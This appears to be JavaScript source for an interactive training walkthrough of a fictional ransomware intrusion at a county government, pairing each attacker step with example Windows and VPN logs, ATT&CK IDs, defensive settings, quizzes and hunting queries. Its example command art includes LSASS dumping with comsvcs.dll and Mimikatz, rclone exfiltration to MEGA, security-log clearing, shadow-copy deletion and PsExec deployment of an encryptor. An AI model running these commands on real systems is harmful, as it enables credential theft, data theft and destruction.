        { a: 0, b: 1, label: 'jlee + pw' },
        { a: 1, b: 2, label: 'check pw' },
        { a: 2, b: 3, label: 'approve?' },
        { a: 3, self: 'ignored', left: true },
        { a: 2, b: 1, label: 'reject', ret: true },
        { a: 1, b: 0, label: 'refused', ret: true, cls: 'blu' },
      ] : [
        { a: 0, b: 1, label: 'jlee + pw' },
        { a: 1, b: 2, label: 'check pw' },
        { a: 2, b: 1, label: 'accept', ret: true },
        { a: 1, b: 0, label: 'session', ret: true, cls: 'acc' },
      ], 0, { all: true, gx: 118, lw: 96 }),
      art: {
        title: 'Cisco ASA syslog (example)',
        lang: 'log',
        body: (s) => (s.mfa
          ? '2026-12-12T02:05:52Z asa01 %ASA-6-113005: AAA user authentication Rejected : reason = AAA failure : server = 10.20.1.40 : user = jlee : user IP = 203.0.113.77'
          : '2026-12-12T02:04:50Z asa01 %ASA-6-113004: AAA user authentication Successful : server = 10.20.1.40 : user = jlee\n2026-12-12T02:04:51Z asa01 %ASA-6-113039: Group <AnyConnect-Staff> User <jlee> IP <203.0.113.77> AnyConnect parent session started.\n2026-12-12T02:04:53Z asa01 %ASA-6-722051: Group <AnyConnect-Staff> User <jlee> IP <203.0.113.77> IPv4 Address <10.20.250.14> IPv6 address <::> assigned to session'),
      },
    });

    st({
      text: 'When the [[vpn|VPN]] gateway itself has an unpatched flaw, the attacker does not need a password at all: exploits were the most common way in for the sixth year running in Mandiant\'s 2025 investigations, at 32% of cases[^mtrends].',
      title: 'The other way in: exploiting the gateway (example)',
      frames: [
        { cap: 'The attacker scans the internet for VPN gateways that report a vulnerable software version.', ms: 2400 },
        { cap: 'One crafted request runs the attacker\'s code on the gateway (T1190, Exploit Public-Facing Application).', ms: 2600 },
        { cap: 'The attacker plants a backdoor on the gateway. Many [[edge|edge devices]] cannot run EDR, so nothing on the device reports it[^mtrends].', ms: 2800 },
        { cap: 'From the gateway the attacker uses passwords stored in its configuration to reach the county network, and the intrusion continues as before.', ms: 2800 },
      ],
      draw: (f) => Seq([['Attacker', 'a', 'attacker'], ['VPN gateway', 'v', 'vpn'], ['County network', 'n', 'server']], [
        { a: 0, b: 1, label: 'version?' },
        { a: 0, b: 1, label: 'exploit' },
        { a: 1, self: 'backdoor' },
        { a: 1, b: 2, label: 'saved passwords' },
      ], f, { gx: 160, lw: 112 }),
    });

    const STUDY = {
      mandiant: [{ label: 'Exploit', v: 32, cls: 'acc' }, { label: 'Voice phishing', v: 11, cls: 'blu' }, { label: 'Prior compromise', v: 10, cls: 'ink' }, { label: 'Email phishing', v: 6, cls: '' }, { label: 'All other', v: 41, cls: 'off' }],
      verizon: [{ label: 'Exploit', v: 31, cls: 'acc' }, { label: 'Phishing', v: 16, cls: 'blu' }, { label: 'Credential abuse', v: 13, cls: 'ink' }, { label: 'Pretexting', v: 6, cls: '' }, { label: 'All other', v: 34, cls: 'off' }],
      sophos: [{ label: 'Exploit', v: 16.04, cls: 'acc' }, { label: 'Compromised credentials', v: 42.06, cls: 'ink' }, { label: 'Brute force', v: 15.58, cls: 'blu' }, { label: 'Phishing', v: 6.35, cls: '' }, { label: 'All other', v: 19.97, cls: 'off' }],
    };
    st({
      text: 'Studies disagree about which way in is most common because they see different victims: Mandiant and Verizon put exploits first, while Sophos, whose cases are mostly organizations under 1,000 employees, finds stolen and guessed passwords far ahead[^mtrends][^dbir][^sophos].',
      title: 'How attackers got in, share of cases',
      state: { study: 'mandiant' },
      controls: [{ k: 'study', type: 'choice', label: 'Study', options: [['mandiant', 'Mandiant 2026'], ['verizon', 'Verizon 2026'], ['sophos', 'Sophos 2026']] }],
      cap: (s) => ({
        mandiant: 'Mandiant, investigations in 2025. "Prior compromise" (access left by an earlier intruder) came third overall, at 10%, but first in ransomware cases, at 30%[^mtrends][^mtblog].',
        verizon: 'Verizon, 20,023 breaches (not counting errors and misuse). Exploitation rose from 20% to 31% and passed credential abuse, previously the most common way in[^dbir].',
        sophos: 'Sophos, 661 cases, by root cause rather than first step. 59% of the cases involved a lack of MFA[^sophos].',
      }[s.study]),
      draw: (f, s) => Split(STUDY[s.study], { width: 470, stagger: true }),
    });

    q({
      q: 'On Saturday morning an analyst sees that jlee\'s VPN session on Friday at 18:04 came from 203.0.113.77, an address she has never used. What is the best first step?',
      choices: ['Email jlee and ask whether it was her', 'Call jlee on a known phone number; if it was not her, end the session, disable the account and start the incident process', 'Block 203.0.113.77 at the firewall and close the ticket'],
      a: 1,
      why: 'Calling a known number confirms the login without tipping off an attacker who may also read jlee\'s email. Disabling the account ends the attacker\'s access whatever address they use next.',
      hints: ['If the password is stolen, the attacker may be reading that mailbox.', '', 'The attacker still has a working password and can rent another address in minutes.'],
    });

    // ============================================================ chapter 3
    ch('Hours 1 to 5: from one desktop to the whole domain');
    const DISC = [
      ['nltest /dclist:alder', 'T1018', 'the domain controllers, DC01 and DC02', 'nltest.exe'],
      ['nltest /domain_trusts', 'T1482', 'which other domains trust this one (none here); each trust is a path into another network', 'nltest.exe'],
      ['net group "Domain Admins" /domain', 'T1069.002', 'the six members of Domain Admins, including adm_rgarcia of the help desk (example)', 'net.exe'],
      ['AdFind.exe -f "(objectcategory=computer)"', 'T1018', 'every computer account in Active Directory: 2,950 names such as FS01 and BK01 (example)', 'AdFind.exe'],
      ['net view \\\\FS01', 'T1135', 'the shares on FS01: HR, Finance, Elections', 'net.exe'],
      ['advanced_ip_scanner.exe', 'T1046', 'which addresses answer on ports 445 (file sharing) and 3389 (remote desktop)', 'advanced_ip_scanner.exe'],
    ];
    const DTIME = ['02:31:12', '02:31:40', '02:33:05', '02:41:57', '02:52:30', '03:10:44'];
    st({
      text: 'In the first three hours the attacker maps the network with built-in Windows commands and free admin tools; [[cisa|CISA]] lists the same kinds of tools in its advisory on the Akira ransomware group[^akira].',
      title: 'Click a command to see what it tells the attacker',
      state: { cmd: 2 },
      calc: (s) => ({ learned: DISC[s.cmd][2], tid: DISC[s.cmd][1] }),
      cap: 'Learned: {learned} ({tid}).',
      draw: (f, s) => Table([['Command the attacker ran', 'ATT&CK'], ...DISC.map((d, i) => [{ s: d[0], mono: true, set: ['cmd', i] }, { s: d[1], mono: true, set: ['cmd', i] }])], { colW: [330, 92], hi: { [s.cmd + 1]: 'acc' } }),
      art: { title: 'Event 4688 on PKS-WS-114, process created (example, UTC)', lang: 'log', body: DISC.map((d, i) => `2026-12-12T${DTIME[i]}Z PKS-WS-114 4688 SubjectUserName=jlee NewProcessName=${d[3]} CommandLine=${d[0]}`).join('\n'), hl: (s) => [s.cmd] },
      note: 'These command lines appear in event 4688 only if command-line auditing is switched on, and it is off by default[^mscmd].',
    });

    st({
      text: 'Because jlee is a [[localadmin]] of her own desktop, the attacker can copy the memory of [[lsass]] to a file and read the [[hash|password hashes]] of everyone signed in there, including a help-desk administrator who fixed a printer that afternoon and never signed out[^t1003].',
      title: 'Dumping LSASS with a Windows file (example)',
      frames: [
        { cap: 'Hour 3.5 (Fri 21:34): tasklist shows that lsass.exe has process ID 712 (example).', hl: [0, 1], ms: 2400 },
        { cap: 'rundll32 calls the MiniDump function in comsvcs.dll, a normal Windows file, and writes the memory of LSASS to x.dmp (T1003.001).', hl: [2], ms: 2800 },
        { cap: 'The attacker downloads x.dmp through the VPN and opens it with [[mimikatz]] on their own machine, where the county\'s [[edr|EDR]] cannot see it.', hl: [4, 5, 6], ms: 2800 },
        { cap: 'Out comes the [[ntlm]] hash of adm_rgarcia, a member of [[domainadmin]]. With NTLM a hash works like the password itself.', hl: [7, 8, 9], ms: 3000 },
      ],
      draw: (f) => Stages(['Find LSASS (PID 712)', 'Dump its memory to x.dmp', 'Read x.dmp with Mimikatz', 'adm_rgarcia\'s hash'], { on: f, done: true, bw: 104, perRow: 4 }),
      art: {
        title: 'Commands and output (example)',
        lang: 'text',
        body: String.raw`C:\> tasklist /fi "imagename eq lsass.exe"
lsass.exe                      712 Services                   0     61,204 K
C:\> rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Windows\Temp\x.dmp full

(on the attacker's own machine)
mimikatz # sekurlsa::minidump x.dmp
mimikatz # sekurlsa::logonpasswords
         * Username : adm_rgarcia
         * Domain   : ALDER
         * NTLM     : 3f1c6e0b0a9d4e7c8b2a51d6e4f09a77   (made-up value)`,
      },
    });

    st({
      text: 'Three settings decide what the attacker can take from jlee\'s desktop: removing her local administrator rights, turning on [[lsaprot]], and giving the help desk a separate account that cannot sign in to [[dc|domain controllers]][^srguide][^mslsa].',
      title: 'Switch the settings and follow the attempt',
      state: { notAdmin: false, ppl: false, tier: false },
      controls: [
        { k: 'notAdmin', type: 'toggle', label: 'jlee is not a local admin' },
        { k: 'ppl', type: 'toggle', label: 'LSA protection on' },
        { k: 'tier', type: 'toggle', label: 'Help desk uses a desktop-only admin' },
      ],
      calc: (s) => ({
        got: s.notAdmin ? 'nothing: jlee\'s account cannot read another user\'s process, so the attacker must first find a way to become administrator'
          : s.ppl ? 'nothing: LSASS runs as a protected process, so rundll32 gets "access denied"'
          : s.tier ? 'the hash of adm_ws_rgarcia, which administers desktops only; DC01 refuses it'
          : 'the hash of a Domain Admin, which DC01 accepts',
      }),
      cap: 'The attacker gets {got}.',
      draw: (f, s) => {
        const blocked = s.notAdmin || s.ppl;
        const b = [
          { s: 'jlee is a local admin?', sub: s.notAdmin ? 'no' : 'yes', cls: s.notAdmin ? 'blu' : 'acc' },
          { s: 'Read LSASS memory?', sub: s.notAdmin ? 'not reached' : s.ppl ? 'access denied' : 'yes', cls: s.notAdmin ? 'off' : s.ppl ? 'blu' : 'acc' },
          { s: 'Whose hash is in memory?', sub: blocked ? 'not reached' : s.tier ? 'desktop admin' : 'Domain Admin', cls: blocked ? 'off' : s.tier ? 'blu' : 'acc' },
          { s: 'Can it sign in to DC01?', sub: blocked ? 'not reached' : s.tier ? 'no' : 'yes', cls: blocked ? 'off' : s.tier ? 'blu' : 'acc' },
        ];
        return Stages(b, { bw: 200, perRow: 2 });
      },
      art: {
        title: 'What was applied to PKS-WS-114 (in practice, Group Policy for every desktop)',
        lang: 'sh',
        body: (s) => [
          s.notAdmin && String.raw`net localgroup Administrators ALDER\jlee /delete`,
          s.ppl && String.raw`reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f   & rem takes effect after a restart`,
          s.tier && 'rem help desk uses adm_ws_rgarcia (Workstation Admins group, not Domain Admins) on desktops',
          !s.notAdmin && !s.ppl && !s.tier && 'rem nothing applied: jlee is a local administrator and LSASS is unprotected',
        ].filter(Boolean).join('\n'),
      },
    });

    const LT = [
      [2, 'Interactive', 'at the keyboard', 'PKS-WS-114 4624 TargetUserName=jlee LogonType=2 LogonProcessName=User32 AuthenticationPackageName=Negotiate', 'Not used in this case: the attacker never sat at a keyboard.'],
      [3, 'Network', 'file share, PsExec, Impacket, pass-the-hash', 'DC01 4624 TargetUserName=adm_rgarcia LogonType=3 IpAddress=10.20.250.14 LogonProcessName=NtLmSsp AuthenticationPackageName=NTLM', 'In this case: adm_rgarcia from the VPN address 10.20.250.14 on DC01, signed in with NTLM, which is the stolen hash at work.'],
      [4, 'Batch', 'scheduled task', 'FS01 4624 TargetUserName=svc_backup LogonType=4 LogonProcessName=Advapi', 'Not used in this case. A scheduled task the attacker creates for persistence would show here.'],
      [5, 'Service', 'a service starts under an account', 'FS01 4624 TargetUserName=SYSTEM LogonType=5 LogonProcessName=Advapi', 'Seen every time a service starts, so on its own it means little.'],
      [7, 'Unlock', 'screen unlocked', 'PKS-WS-114 4624 TargetUserName=jlee LogonType=7 LogonProcessName=User32', 'Not used in this case.'],
      [9, 'NewCredentials', 'runas /netonly; Mimikatz pass-the-hash', 'PKS-WS-114 4624 TargetUserName=jlee TargetOutboundUserName=adm_rgarcia LogonType=9 LogonProcessName=seclogo', 'Not used in this case, because the attacker used the hash from their own machine; had they used Mimikatz on the desktop, this record would appear.'],
      [10, 'RemoteInteractive', 'remote desktop (RDP)', 'PKS-WS-114 4624 TargetUserName=jlee LogonType=10 IpAddress=10.20.250.14 LogonProcessName=User32', 'In this case: jlee from 10.20.250.14 on PKS-WS-114, on a Friday evening; she never uses remote desktop.'],
      [11, 'CachedInteractive', 'laptop sign-in away from the network', 'LAPTOP-0412 4624 TargetUserName=jlee LogonType=11 LogonProcessName=User32', 'Not used in this case.'],
    ];
    st({
      text: 'Windows records every successful sign-in as [[eventid|event]] 4624, and its LogonType field says how the account arrived; here type 10 marks the attacker\'s remote desktop session and type 3 the network logon to DC01[^ms4624].',
      title: 'Click a logon type',
      state: { lt: 3 },
      calc: (s) => { const r = LT.find((x) => x[0] === s.lt); return { ltName: r[1], ltNote: r[4] }; },
      cap: 'Type {lt}, {ltName}. {ltNote}',
      draw: (f, s) => Table([['Type', 'Name', 'Typical cause'], ...LT.map((r) => [{ s: String(r[0]), mono: true, set: ['lt', r[0]] }, { s: r[1], set: ['lt', r[0]] }, { s: r[2], set: ['lt', r[0]] }])], { colW: [48, 140, 250], hi: { [LT.findIndex((r) => r[0] === s.lt) + 1]: 'acc' } }),
      art: { title: 'Event 4624 of this type (example)', lang: 'log', body: (s) => LT.find((r) => r[0] === s.lt)[3], hl: [0] },
    });

    st({
      text: 'With the stolen hash the attacker asks DC01 to replicate, as a second [[dc|domain controller]] would, and receives every password hash in the domain, including that of [[krbtgt]]; an hour later the attacker creates a domain admin account of their own[^msrepl][^ms4662].',
      title: '[[dcsync|DCSync]] and a new admin, as DC01 records them (example)',
      frames: [
        { cap: 'Hour 4 (Fri 22:04): DC01 records an [[ntlm|NTLM]] network logon by adm_rgarcia from the VPN address 10.20.250.14 (4624, type 3) and the admin rights it carries (4672).', hl: [0, 1], ms: 3200 },
        { cap: 'A tool such as [[impacket]]\'s secretsdump asks for replication. DC01 logs 4662 with the ID of the "Replicating Directory Changes All" right, but only if directory-service auditing is on.', hl: [2], ms: 3200 },
        { cap: 'DC01 answers with the hash of every account. With the krbtgt hash the attacker can forge [[kerberos|Kerberos]] tickets for any account (T1003.006).', hl: [2], ms: 2800 },
        { cap: 'Hour 5 (Fri 23:05): the attacker creates itadmin, a name chosen to look like a real IT account (4720).', hl: [3], ms: 2600 },
        { cap: 'itadmin joins Domain Admins (4728). The attacker no longer depends on the stolen account (T1136.002).', hl: [4], ms: 2800 },
      ],
      draw: (f) => Seq([['Attacker (VPN)', 'a', 'attacker'], ['DC01', 'd', 'server']], [
        { a: 0, b: 1, label: 'NTLM logon: adm_rgarcia', time: '4624, 4672' },
        { a: 0, b: 1, label: 'replicate all secrets', time: '4662' },
        { a: 1, b: 0, label: 'every hash, incl. krbtgt', ret: true },
        { a: 0, b: 1, label: 'create user itadmin', time: '4720' },
        { a: 0, b: 1, label: 'add to Domain Admins', time: '4728' },
      ], f, { gx: 240, lw: 120, tw: 84 }),
      art: {
        title: 'DC01 Security log (example, UTC)',
        lang: 'log',
        body: `2026-12-12T06:04:41Z DC01 4624 TargetUserName=adm_rgarcia LogonType=3 IpAddress=10.20.250.14 AuthenticationPackageName=NTLM
2026-12-12T06:04:41Z DC01 4672 SubjectUserName=adm_rgarcia PrivilegeList=SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege …
2026-12-12T06:06:03Z DC01 4662 SubjectUserName=adm_rgarcia ObjectServer=DS AccessMask=0x100 Properties={1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
2026-12-12T07:05:19Z DC01 4720 SubjectUserName=adm_rgarcia TargetUserName=itadmin
2026-12-12T07:05:44Z DC01 4728 SubjectUserName=adm_rgarcia MemberName=CN=itadmin,CN=Users,DC=ad,DC=alder-county,DC=example TargetUserName=Domain Admins`,
      },
    });

    q({
      q: 'Which single record on DC01 best separates the DCSync from normal administration?',
      choices: ['4624, logon type 3, by adm_rgarcia', '4662 with the "Replicating Directory Changes All" ID, requested by an account that is not a domain controller', '4672, special privileges assigned to adm_rgarcia'],
      a: 1,
      why: 'Domain controllers replicate all the time, but they do it with their computer accounts, whose names end in $ (for example DC02$). A person\'s admin account asking for replication from a VPN address is DCSync.',
      hints: ['Admins sign in to DC01 over the network every day.', '', '4672 appears every time any administrator signs in.'],
    });

    // ============================================================ chapter 4
    ch('Hours 6 to 40: spread, steal, blind the defenders');
    st({
      text: 'As a domain admin the attacker reaches every Windows server with tools the county\'s IT staff also use: [[psexec]] to run commands, [[rdp|remote desktop]] to see screens, and [[anydesk]] as a back door that does not depend on the [[vpn|VPN]][^akira][^sophos].',
      title: 'Spreading through the county (example)',
      frames: [
        { cap: 'Hour 6 (Sat 00:04): PsExec installs a service on FS01 and runs commands as SYSTEM. FS01 logs 7045, a new service named PSEXESVC[^jpcert].', hl: [0], ms: 3000 },
        { cap: 'Hour 9: remote desktop from PKS-WS-114 (10.20.31.114) to BK01, the backup server, as itadmin (4624, type 10).', hl: [1], ms: 2800 },
        { cap: 'Hour 11: AnyDesk is installed on FS01 (T1219.002). It connects out through AnyDesk\'s servers, so it keeps working if the county turns off the VPN. Sophos found AnyDesk the most abused remote access tool in its 2025 cases[^sophos].', hl: [2], ms: 3400 },
        { cap: 'Hours 12 to 24: the same PsExec pattern reaches 41 more servers, BK01 among them, and each logs its own 7045.', hl: [3], ms: 2800 },
      ],
      draw: (f) => Net({
        nodes: {
          ws: { at: [1, 0], icon: 'desktop', label: 'PKS-WS-114', sub: 'attacker\'s base', cls: 'acc' },
          any: { at: [0, 1], icon: 'cloud', label: 'AnyDesk relay', sub: 'internet', cls: f >= 2 ? 'acc' : 'off' },
          fs: { at: [1, 1], icon: 'server', label: 'FS01', sub: 'file server', cls: 'acc' },
          bk: { at: [2, 1], icon: 'db', label: 'BK01', sub: 'backup server', cls: f >= 1 ? 'acc' : '' },
          srv: { at: [2, 2], icon: 'server', label: '40 servers', sub: 'courts, sheriff …', cls: f >= 3 ? 'acc' : '' },
        },
        links: [
          { a: 'ws', b: 'fs', label: 'PsExec', cls: 'acc', pkt: f === 0 ? 0.5 : null },
          f >= 1 && { a: 'ws', b: 'bk', label: 'RDP', cls: 'acc', pkt: f === 1 ? 0.5 : null },
          f >= 2 && { a: 'fs', b: 'any', label: 'AnyDesk', cls: 'acc', both: true, pkt: f === 2 ? 0.5 : null },
          f >= 3 && { a: 'ws', b: 'srv', label: 'PsExec', cls: 'acc', pkt: f === 3 ? 0.6 : null, lpos: 0.86 },
        ].filter(Boolean),
        zones: [{ from: [1, 0], to: [2, 2], label: 'county network' }],
      }, { cw: 146, rh: 112 }),
      art: {
        title: 'Evidence on the servers (example, UTC)',
        lang: 'log',
        body: String.raw`2026-12-12T08:04:22Z FS01 System 7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\PSEXESVC.exe StartType=demand start AccountName=LocalSystem
2026-12-12T11:04:10Z BK01 Security 4624 TargetUserName=itadmin LogonType=10 IpAddress=10.20.31.114
2026-12-12T13:15:37Z FS01 Security 4688 SubjectUserName=itadmin CommandLine="C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent"
2026-12-12T14:20:05Z FIN-APP01 System 7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\PSEXESVC.exe (40 more servers, BK01 among them, by 2026-12-13T02:00Z)`,
      },
    });

    st({
      text: 'From hour 26 the attacker copies the HR and finance shares to [[mega]] with [[rclone]]; at a speed limit of {bw} MiB/s the 380 [[gib]] take {hrs} hours, and an upload alarm set at {thr} GiB an hour {verdict}[^rclone].',
      title: 'Upload speed against the alarm (example)',
      state: { bw: 12, thr: 25 },
      controls: [
        { k: 'bw', type: 'range', min: 1, max: 40, step: 1, label: 'Attacker\'s --bwlimit (MiB/s)', fmt: (v) => String(v) },
        { k: 'thr', type: 'range', min: 5, max: 100, step: 5, label: 'Alarm threshold (GiB an hour from one server)', fmt: (v) => String(v) },
      ],
      calc: (s) => {
        const r = (s.bw * 3600) / 1024;
        return { gph: Math.round(r * 10) / 10, hrs: Math.round((380 / r) * 10) / 10, fires: r > s.thr, verdict: r > s.thr ? 'fires within the first hour' : 'never fires' };
      },
      cap: (s) => (s.fires ? 'A volume alarm catches fast copying. An attacker who copies more slowly than the threshold takes longer but does not set off the alarm.' : 'Slow copying stays under a volume alarm, so also alert on the rclone program itself and on uploads to storage services the county does not use.'),
      draw: (f, s) => V([
        Bars([{ label: 'Upload rate', v: s.gph, text: s.gph + ' GiB/h', cls: s.fires ? 'acc' : '' }, { label: 'Alarm threshold', v: s.thr, text: s.thr + ' GiB/h', cls: 'blu' }], { width: 220, max: 141 }),
        H([Stat(s.hrs + ' h', 'to copy 380 GiB'), Stat(s.fires ? 'alarm' : 'no alarm', s.fires ? 'in the first hour' : 'during the copy', { cls: s.fires ? 'blu' : 'acc' })], { gap: 48 }),
      ], { gap: 16 }),
      art: {
        title: 'Commands on FS01 (example; rclone reads --bwlimit 12M as 12 MiB/s)',
        lang: 'sh',
        body: (s) => String.raw`rclone.exe copy \\FS01\HR mega:alder-hr --transfers 16 --max-age 3y --ignore-existing --bwlimit ${s.bw}M -q --config C:\ProgramData\rc.conf
rclone.exe copy \\FS01\Finance mega:alder-fin --transfers 16 --max-age 3y --ignore-existing --bwlimit ${s.bw}M -q --config C:\ProgramData\rc.conf`,
        hl: [0, 1],
      },
    });

    const IMP = [['shield', 'EDR', 'T1685'], ['doc', 'Event logs', 'T1685.005'], ['clock', 'Shadow copies', 'T1490'], ['db', 'Backups', 'T1490']];
    st({
      text: 'At hour 40 the attacker turns on the defenders\' own tools; since April 2026, [[attack]] files these moves under their own tactic, Defense Impairment (TA0112), separate from Stealth, which covers blending in[^attackupd].',
      title: 'Blinding the defenders, Sunday 10:04 (example)',
      frames: [
        { cap: 'With itadmin\'s rights the attacker uninstalls [[edr|EDR]] from every server (T1685, Disable or Modify Tools). The EDR console shows the sensors going offline.', hl: [0], ms: 3000 },
        { cap: '`wevtutil cl Security` empties the Security log. The empty log keeps one record, event 1102, which names the account that cleared it (T1685.005).', hl: [1, 2], ms: 3000 },
        { cap: '`vssadmin.exe delete shadows /all /quiet` deletes the Windows [[shadow|shadow copies]] (T1490, Inhibit System Recovery).', hl: [3], ms: 2800 },
        { cap: 'In the backup console on BK01 the attacker deletes the backup jobs and their stored restore points (T1490). Only backups the attacker cannot reach survive.', hl: [4], ms: 3000 },
      ],
      draw: (f) => H(IMP.map(([ic, lab, id], i) => Node(ic, lab, { sub: id, cls: i < f ? 'acc' : i === f ? 'acc pop' : 'off', lw: 104 })), { gap: 14 }),
      art: {
        title: 'Evidence (example, UTC)',
        lang: 'log',
        body: `2026-12-13T18:05:02Z EDR console: sensors offline on every server (FS01, BK01, DC01, …)
2026-12-13T18:09:45Z BK01 Security 4688 SubjectUserName=itadmin CommandLine="wevtutil cl Security"
2026-12-13T18:09:45Z BK01 Security 1102 SubjectUserName=itadmin (the audit log was cleared)
2026-12-13T18:14:02Z FS01 Security 4688 SubjectUserName=itadmin CommandLine="vssadmin.exe delete shadows /all /quiet"
2026-12-13T18:31:50Z BK01 backup console: job "Nightly-Servers" and its restore points deleted by ALDER\\itadmin`,
      },
      note: 'The 4688 record of wevtutil survives only where logs were already copied to a SIEM: clearing the log deletes it on BK01.',
    });

    q({
      q: 'Alder County sets its upload alarm at 25 GiB an hour. The attacker runs rclone with --bwlimit 5M. What happens?',
      choices: ['The alarm fires within the first hour', 'The alarm never fires, and the copy takes about 22 hours instead of 9', 'rclone cannot copy that slowly and stops'],
      a: 1,
      why: '5 MiB/s is 5 × 3,600 / 1,024 ≈ 17.6 GiB an hour, under the 25 GiB threshold; 380 GiB at that rate takes about 21.6 hours.',
      hints: ['Work out GiB an hour: MiB/s × 3,600 / 1,024.', '', '--bwlimit accepts any limit; a lower one only slows the copy.'],
    });

    // ============================================================ chapter 5
    ch('Hour 52: encryption, and reading the evidence backward');
    st({
      text: 'At hour 52, 22:04 on a Sunday, [[psexec|PsExec]] starts the encryptor on every server at once; Sophos found that 88% of the ransomware in its 2025 cases was launched outside the victim\'s business hours[^sophos].',
      title: 'The note left in every folder (made-up)',
      cap: 'The threat to publish stolen files works even if the county restores everything from backups. T1486 is Data Encrypted for Impact; T1489, Service Stop, frees the database files so they can be encrypted.',
      draw: () => Doc('README_ALDER.txt', [
        'Alder County, your network is encrypted.',
        { s: 'We also copied 380 GB of your files: HR records, payroll, finance.', cls: 'acc' },
        'Contact us within 5 days or we publish them on our blog.',
        'Do not rename files or run recovery tools: you will damage them.',
        'Talk to us only here: http://[address].onion/chat',
        'Your ID: ALD-7F3C2',
      ], { width: 440, icon: 'doc', tag: 'made-up', tagCls: 'ink' }),
      art: {
        title: 'Evidence from Sunday night (example, UTC)',
        lang: 'log',
        body: String.raw`2026-12-14T06:04:02Z PKS-WS-114 4688 SubjectUserName=itadmin CommandLine="PsExec64.exe @C:\ProgramData\hosts.txt -accepteula -s -d -c C:\ProgramData\svc64.exe"
2026-12-14T06:04:33Z FIN-DB01 4688 SubjectUserSid=S-1-5-18 SubjectUserName=FIN-DB01$ NewProcessName=C:\Windows\svc64.exe
2026-12-14T06:04:35Z FIN-DB01 4688 ParentProcessName=C:\Windows\svc64.exe CommandLine="net stop MSSQLSERVER /y"
2026-12-14T06:09:50Z FS01 file created: \\FS01\HR\README_ALDER.txt`,
      },
    });

    const TL_OK = [['2026-12-12 02:04:51Z', 'asa01', 'VPN session: jlee from 203.0.113.77'], ['2026-12-12 02:21:07Z', 'PKS-WS-114', '4624 type 10: jlee from 10.20.250.14'], ['2026-12-12 05:34:40Z', 'PKS-WS-114', '4688 rundll32 comsvcs.dll MiniDump'], ['2026-12-12 06:06:03Z', 'DC01', '4662 replication by adm_rgarcia'], ['2026-12-13 04:04:10Z', 'fw01', '42 GiB/h upload to MEGA starts']];
    const TL_BAD = [['2026-12-11 18:21:07Z', 'PKS-WS-114', '4624 type 10: jlee from 10.20.250.14'], ['2026-12-11 21:34:40Z', 'PKS-WS-114', '4688 rundll32 comsvcs.dll MiniDump'], ['2026-12-11 22:06:03Z', 'DC01', '4662 replication by adm_rgarcia'], ['2026-12-12 02:04:51Z', 'asa01', 'VPN session: jlee from 203.0.113.77'], ['2026-12-13 04:04:10Z', 'fw01', '42 GiB/h upload to MEGA starts']];
    st({
      text: 'Responders rebuild the story by merging logs, and the first trap is time zones: the VPN logs in [[utc]] while an Event Viewer export shows local time, so a script must convert before it sorts.',
      title: 'What the script prints',
      state: { utc: true },
      controls: [{ k: 'utc', type: 'toggle', label: 'Convert local times to UTC before sorting' }],
      cap: (s) => (s.utc ? 'Correct order: the VPN session first, then the remote desktop logon 16 minutes later.' : 'Wrong order: the remote desktop logon now appears 8 hours before the VPN session it came through.'),
      draw: (f, s) => Table([['Time (as printed)', 'Host', 'Event'], ...(s.utc ? TL_OK : TL_BAD).map((r) => [{ s: r[0], mono: true }, r[1], r[2]])], { colW: [168, 92, 210], size: 12, hi: s.utc ? { 1: 'blu', 2: 'blu' } : { 1: 'acc', 4: 'acc' } }),
      art: {
        title: 'timeline.py (Python 3, standard library)',
        lang: 'py',
        body: (s) => `from datetime import datetime, timedelta, timezone

PST = timezone(timedelta(hours=-8))  # Alder County in December

events = [  # (host, time as the log wrote it, what happened)
    ("asa01", "2026-12-12T02:04:51Z", "VPN session: jlee from 203.0.113.77"),
    ("PKS-WS-114", "12/11/2026 09:34:40 PM", "4688 rundll32 comsvcs.dll MiniDump"),
    ("DC01", "12/11/2026 10:06:03 PM", "4662 replication by adm_rgarcia"),
    ("fw01", "2026-12-13T04:04:10Z", "42 GiB/h upload to MEGA starts"),
    ("PKS-WS-114", "12/11/2026 06:21:07 PM", "4624 type 10: jlee from 10.20.250.14"),
]

def to_utc(ts):
    if ts.endswith("Z"):  # ISO 8601, already UTC
        return datetime.fromisoformat(ts[:-1]).replace(tzinfo=timezone.utc)
    local = datetime.strptime(ts, "%m/%d/%Y %I:%M:%S %p")
${s.utc ? '    return local.replace(tzinfo=PST).astimezone(timezone.utc)' : '    return local.replace(tzinfo=timezone.utc)  # bug: local time read as UTC'}

for host, ts, what in sorted(events, key=lambda e: to_utc(e[1])):
    print(to_utc(ts).strftime("%Y-%m-%d %H:%M:%SZ"), host, what)`,
        hl: [16],
      },
    });

    const BACK = [
      { t: 'Mon 07:00', s: 'Staff find ransom notes on every server', sub: 'Which machine started the encryptor?', w: 'the ransom notes' },
      { t: 'Sun 22:04', s: 'PsExec on PKS-WS-114, run as itadmin, starts svc64.exe', sub: 'Who is itadmin?', w: 'itadmin, the account that ran PsExec' },
      { t: 'Fri 23:05', s: 'adm_rgarcia created itadmin on DC01 (4720)', sub: 'Where did adm_rgarcia sign in from?', w: 'adm_rgarcia, who created itadmin' },
      { t: 'Fri 22:04', s: 'adm_rgarcia signed in to DC01 from 10.20.250.14 with NTLM (4624)', sub: 'Who had 10.20.250.14?', w: 'the VPN address 10.20.250.14' },
      { t: 'Fri 18:04', s: '10.20.250.14 was jlee\'s VPN session (722051)', sub: 'Where did jlee connect from?', w: 'jlee\'s VPN session' },
      { t: 'Fri 18:04', s: 'The session came from 203.0.113.77, a rented server (113039)', sub: 'jlee was at home, so her password was stolen.', w: '203.0.113.77, the attacker\'s rented server' },
    ];
    const BQ = [
      'SecurityEvent\n| where EventID == 4688 and NewProcessName endswith "svc64.exe"\n| summarize first_run = min(TimeGenerated) by Computer\n| order by first_run asc',
      'SecurityEvent\n| where EventID == 4688 and CommandLine has "svc64.exe"\n| project TimeGenerated, Computer, SubjectUserName, CommandLine\n| order by TimeGenerated asc',
      'SecurityEvent\n| where EventID == 4720 and TargetUserName == "itadmin"\n| project TimeGenerated, Computer, SubjectUserName',
      'SecurityEvent\n| where EventID == 4624 and TargetUserName == "adm_rgarcia"\n| project TimeGenerated, Computer, LogonType, IpAddress, AuthenticationPackageName',
